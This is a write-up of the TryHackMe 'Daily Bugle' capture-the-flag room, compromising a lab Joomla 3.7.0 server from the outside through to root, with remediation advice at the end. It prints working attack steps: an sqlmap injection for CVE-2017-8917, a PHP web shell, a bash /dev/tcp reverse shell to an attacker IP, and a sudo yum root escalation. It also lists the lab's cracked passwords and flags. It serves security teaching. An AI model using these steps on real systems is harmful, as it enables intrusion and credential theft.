# Daily Bugle — TryHackMe Write-up

> **Platform:** TryHackMe · **Difficulty:** Hard · **Path:** Offensive Security / OSCP
> **Author:** Sarra Zidi · [github.com/sarrazidi](https://github.com/sarrazidi)
>
> *This is my own hands-on solution, with my own screenshots. I referenced public
> write-ups to learn the methodology (see Sources), then reproduced and documented
> everything myself.*

A full external-to-root compromise of a Joomla web server: SQL injection on
Joomla 3.7.0 (CVE-2017-8917), credential extraction, offline hash cracking,
authenticated remote code execution through a malicious template, and a Linux
privilege escalation via a misconfigured `sudo` entry.

---

## Summary

| Phase | Technique |
|-------|-----------|
| Recon | `nmap` service/version scan |
| Enumeration | `joomscan` → Joomla 3.7.0 fingerprint |
| Initial access | SQL injection (CVE-2017-8917) → user credentials |
| Credential access | `john` cracking of a bcrypt hash |
| Execution | Joomla admin → template edit → PHP web shell → reverse shell |
| Lateral movement | Password reuse found in a config file |
| Privilege escalation | `sudo yum` abuse (GTFOBins) → root |

**Kill chain (MITRE ATT&CK):**
`T1595` Active Scanning → `T1190` Exploit Public-Facing Application →
`T1110.002` Password Cracking → `T1505.003` Web Shell →
`T1552.001` Credentials in Files → `T1548.003` Sudo Abuse.

---

## 1. Reconnaissance

Scan the target to identify exposed services.

```bash
nmap -sC -sV -oN nmap_initial.txt <TARGET_IP>
```

Three open ports: **22** (SSH), **80** (HTTP / Joomla), **3306** (MySQL). The web
application is the primary attack surface.

---

## 2. Web Enumeration

Fingerprint the CMS and look for a public exploit.

```bash
joomscan -u http://<TARGET_IP>
searchsploit joomla 3.7.0
```

The site runs **Joomla 3.7.0**, vulnerable to **CVE-2017-8917**, an
unauthenticated SQL injection in the `com_fields` component.

---

## 3. Exploitation — SQL Injection (CVE-2017-8917)

The injectable parameter is `list[fullordering]`. I forced the error-based
technique (`--technique=E`) because it is the one that works here and it is
instant, instead of waiting on the slow blind techniques.

```bash
sqlmap -u "http://<TARGET_IP>/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" \
  -p "list[fullordering]" --dbms=mysql --technique=E \
  -D joomla -T "#__users" -C username,password --dump
```

The super-user `jonah` and his bcrypt hash are dumped.

![sqlmap dumping the Joomla users table](screenshots/01-sqli-dump.png)

---

## 4. Credential Access — Cracking the Hash

The hash starts with `$2y$`, so it is **bcrypt**.

```bash
john cred.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=bcrypt
```

Password recovered: **`spiderman123`**.

![john cracking the bcrypt hash](screenshots/02-hash-cracked.png)

---

## 5. Initial Foothold — Web Shell

Logged in to the Joomla back office as `jonah:spiderman123`, then edited the
Protostar template's `error.php` and inserted a PHP web shell on the first line:

```php
<?php system($_GET['cmd']);
```

Triggering it confirms remote code execution as the Apache service account:

```
http://<TARGET_IP>/templates/protostar/error.php?cmd=id
```

![web shell returning uid=48(apache)](screenshots/03-webshell-rce.png)

---

## 6. Reverse Shell

Started a listener, then triggered a reverse shell through the web shell
(URL-encoded payload):

```bash
# attacker
nc -nvlp 4444

# payload sent via error.php?cmd=
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'
```

Caught the interactive shell as `apache`:

![reverse shell connected as apache](screenshots/04-reverse-shell.png)

---

## 7. Lateral Movement

Searched the Joomla configuration file for stored credentials:

```bash
cat /var/www/html/configuration.php | grep -i pass
```

Found a database password — `nv5uz9r3ZEDzVjNu` — that had been **reused** for the
system user `jjameson`:

![password found in configuration.php](screenshots/05-config-password.png)

Switched user and grabbed the user flag:

```bash
su jjameson        # password: nv5uz9r3ZEDzVjNu
cat /home/jjameson/user.txt
```

![su jjameson and the user flag](screenshots/06-user-flag.png)

**🚩 User flag:** `27a260fe3cba712cfdedb1c86d80442e`

---

## 8. Privilege Escalation — `sudo yum`

`jjameson` can run `yum` as root with no password. `yum` loads Python plugins,
and because it runs as root, a malicious plugin spawns a root shell
([GTFOBins](https://gtfobins.github.io/gtfobins/yum/)).

```bash
sudo -l

TF=$(mktemp -d)
cat >$TF/x<<EOF
[main]
plugins=1
pluginpath=$TF
pluginconfpath=$TF
EOF
cat >$TF/y.conf<<EOF
[main]
enabled=1
EOF
cat >$TF/y.py<<EOF
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'
def init_hook(conduit):
    os.execl('/bin/sh','/bin/sh')
EOF
sudo yum -c $TF/x --enableplugin=y

cat /root/root.txt
```

Root shell obtained (`uid=0`):

![root shell and the root flag](screenshots/07-root-flag.png)

**🚩 Root flag:** `eec3d53292b1821868266858d7fa6f79`

---

## Captured Data

| Item | Value |
|------|-------|
| Joomla version | `3.7.0` (CVE-2017-8917) |
| Joomla admin | `jonah` / `spiderman123` |
| Reused config/system password | `nv5uz9r3ZEDzVjNu` |
| User flag | `27a260fe3cba712cfdedb1c86d80442e` |
| Root flag | `eec3d53292b1821868266858d7fa6f79` |

---

## Remediation

1. **Patch the CMS** — Joomla 3.7.0 has a public critical SQLi.
2. **Do not expose MySQL** to the internet; bind to localhost / firewall it.
3. **Enforce strong passwords** — `jonah`'s password was in `rockyou.txt`.
4. **Never reuse credentials**, and restrict permissions on config files.
5. **Least-privilege sudo** — `yum` as root with `NOPASSWD` is trivially abusable.

---

## Sources

This write-up is my own work, executed and verified in the TryHackMe lab. I used
these public resources to learn the methodology:

- GTFOBins — `yum` privilege escalation: https://gtfobins.github.io/gtfobins/yum/
- Exploit-DB — Joomla 3.7.0 SQLi (CVE-2017-8917)
- Community TryHackMe / OSCP write-ups for the general approach
